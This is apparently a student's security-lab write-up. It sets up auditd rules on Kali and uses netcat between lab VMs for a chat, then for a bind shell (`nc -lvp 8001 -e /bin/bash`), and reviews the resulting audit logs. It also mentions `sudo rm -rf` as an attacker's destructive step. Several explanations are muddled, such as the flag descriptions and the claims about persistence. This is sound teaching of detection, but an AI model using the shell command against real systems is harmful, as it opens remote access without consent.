# Deliverable 1:
### Preparation:
* Log in to your Kali Linux VM
* If you haven’t already done so, change your Kali hostname to kali01-<your first name>
* Check if your VM can `sudo apt update`. If you get a signature verification error Run this command: `sudo wget https://archive.kali.org/archive-keyring.gpg -O /usr/share/keyrings/kali-archive-keyring.gpg`
* `sudo apt update && sudo apt upgrade -y`

### Installing Auditd:
Auditd is a user-space component of the Linux Auditing System. It collects and writes audit log file records to the disk. These records can then be viewed using ausearch or aureport.

* Install auditd: `sudo apt install auditd audispd-plugins`
* Enable and start auditd. Check that it’s running:
  * sudo systemctl enable auditd
  * sudo systemctl start auditd
  * sudo systemctl status auditd
* Log out then log back in
* Check that logs are being written using ausearch: `sudo ausearch -m USER_LOGIN -ts recent`. You should be able to see the logs from you just logged in.
  * -m: Lets you search for an event matching a given message type. I.e USER_LOGIN
  * -ts: Specifies how far back you want to search for logs. You can use a specific timestamp or words such as today, boot, yesterday, recent, etc. In this case we use recent, which pulls events from the last 10 minutes.
* Rule #1: We’re going to add an audit rule that logs all executions of /bin/bash
  * Auditctl rules from the command line get erased if you restart your system, so to maintain persistent rules, we are going to create a rules file. `sudo nano /etc/audit/rules.d/netcat-lab.rules`
  * To your file add: `-a always,exit -F arch=b64 -S execve -F path=/usr/bin/bash -k bash-from-nc`
    * -a always, exit specifies that the system should always log this event when the syscall exits.
    * -F arch=b64 matches 64-bit syscalls.
    * -S bind/connect are the network syscalls we are going to be matching.
    * -k specifies the keys that we are going to use to search for these rules later.
* Rules #2 and #3: To the same file, we’re going to add two rules that logs system calls to bind and connect.
  * Bind Rule: `-a always,exit -F arch=b64 -S bind -k socket-bind`
  * Connect Rule: `-a always,exit -F arch=b64 -S connect -k socket-connect`
  * Save file and restart audit using this command: `sudo systemctl restart auditd`
<img width="750" height="199" alt="image" src="https://github.com/user-attachments/assets/cd770111-9528-406a-a730-5f6faaf4b012" />

# Deliverable 2:
# Lets IM on the DL:
Kali 1 VM's IP: 10.0.17.25
Win VM's IP: 10.0.17.19

* Kali: In your terminal type the command `nc -lvp 8001`
  * On Kali, a listener (-l) (lower case L) is started on port 8001 and anyone that connects to it will get a command prompt on Bob's computer. The -v is for verbose mode. It is always a good option, so you know what is going on as the shell is being set up.
* Win: In your terminal type the command `nc X.X.X.X 8001 . Replace X.X.X.X` with Kali’s IP.
* Win: Type “Rut roh… I’m <Your First Name> in SEC250 and now I'm on your host!”
* Kali: You should see the message from Eve.
<img width="911" height="404" alt="image" src="https://github.com/user-attachments/assets/c7e8ebc9-bcbd-4ac4-9917-61f8d2aefbfa" />

# Deliverable 3, 4, and 5:
### But your computer is my computer...
* Kali: Break the previous ncat session (control + c)
* Kali: `nc -lvp 8001 -e /bin/bash`
  * Once the connection is established, the -e /bin/bash argument takes effect. The system runs the /bin/bash shell and redirects its input and output over the network connection.
* Win: `nc X.X.X.X 8001`
  * Win should not see much, but is now logged into Kali's system and can type commands as if she was sitting in front of his host.
* Win: Run the command `hostname`. You should see the computer name of Bob's host.
<img width="408" height="105" alt="image" src="https://github.com/user-attachments/assets/01c6db95-3796-4eff-900c-869e0df72859" />
<img width="386" height="78" alt="image" src="https://github.com/user-attachments/assets/d8a86c49-aead-492b-8402-e3eab1a6c8e8" />

* Win: Run the `ifconfig` which should display the IP address of Bob's system.
<img width="340" height="33" alt="image" src="https://github.com/user-attachments/assets/beabe242-3e1e-423b-8020-937508abdf92" />
<img width="279" height="35" alt="image" src="https://github.com/user-attachments/assets/4da6134d-b6e1-45a4-bd63-9eb53fe50fc4" />

* Win: touch FakeEvidenceHere.txt
  * echo “password is 1337”>FakeEvidenceHere.txt
* Kali: Open new terminal & enter the command: cat FakeEvidenceHere.txt
<img width="428" height="60" alt="image" src="https://github.com/user-attachments/assets/7fcdbda3-a253-495b-8e64-6ececfc43924" />
<img width="418" height="35" alt="image" src="https://github.com/user-attachments/assets/84e132af-5c34-4b89-9bae-283974e19181" />

# Deliverable 6, 7, 8, and 9:
### Switch:
* Break the ncat session (control + c)
* Repeat all of Part 3 and Part 4 with roles switched.
<img width="949" height="356" alt="image" src="https://github.com/user-attachments/assets/c4449e05-0aeb-4f8a-97a0-77b258ed941d" />
<img width="902" height="296" alt="image" src="https://github.com/user-attachments/assets/cb0ffcbd-0958-46eb-bb6f-cb4184a0f9ed" />
<img width="479" height="244" alt="image" src="https://github.com/user-attachments/assets/e9734094-248a-4f62-b1f5-ef93feb3fa31" />
<img width="765" height="243" alt="image" src="https://github.com/user-attachments/assets/fc00875b-4ed4-4865-b2cd-0f86c44291b0" />

I might have to kill bill gates for not including bash on windows. 0/10 trash os.
# Deliverable 10:
### Logs:
To see the results of the rules we created we need to use ausearch.
* To see the results of the /usr/bin/bash rule: `sudo ausearch -k bash-from-nc -i | grep 8001`
  * -k lets us filter events by their key and -i puts the port information into human readable values.
* To see the results of the Bind rule: `sudo ausearch -k socket-bind | grep 8001`
* To see the results of the Connect rule: `sudo ausearch -k socket-connect -i | grep 8001`
<img width="771" height="372" alt="image" src="https://github.com/user-attachments/assets/8169c611-1b32-4fce-881d-2b8a6b84295b" />

# Deliverable 11:
* `nc -lvp 8001` listener executed the commands on the host and `nc X.X.X.X 8001` sent commands that would have been executed if windows didn't suck. Kali executed the commands in variant 1, while Windows should have executed the commands in variant 2.
* `nc -lvp 8001` and `nc -lvp 8001 -e/bin/bash` are different because the first one doesn't execute commands while the second one executes commands and doesn't work on windows. The -e option causes a command to be executed upon logging into the computer. in this case opening bash.
* Sending plaintext demonstrated command execution persistence by adding a file that could be used in the future to regain access via a backdoor. If this lab worked correctly the file would be in either C:// or /etc/
* An attacker could escalate from this by installing other malware that gives them more access, enabling rdp and making an admin user for themselves, or running `sudo rm -rf` to destroy all data.
* The `ausearch` output for bash-from-nc didn't capture anything for me, however it can be assumed that it would include the executed command, timestamp, user, and if the command succeeded or failed/
* If the attacked executed on port 443 instead, there would be no logs as our rules only capture port 8001. We could make the rule capture all ports instead to insure every execution attempt is logged.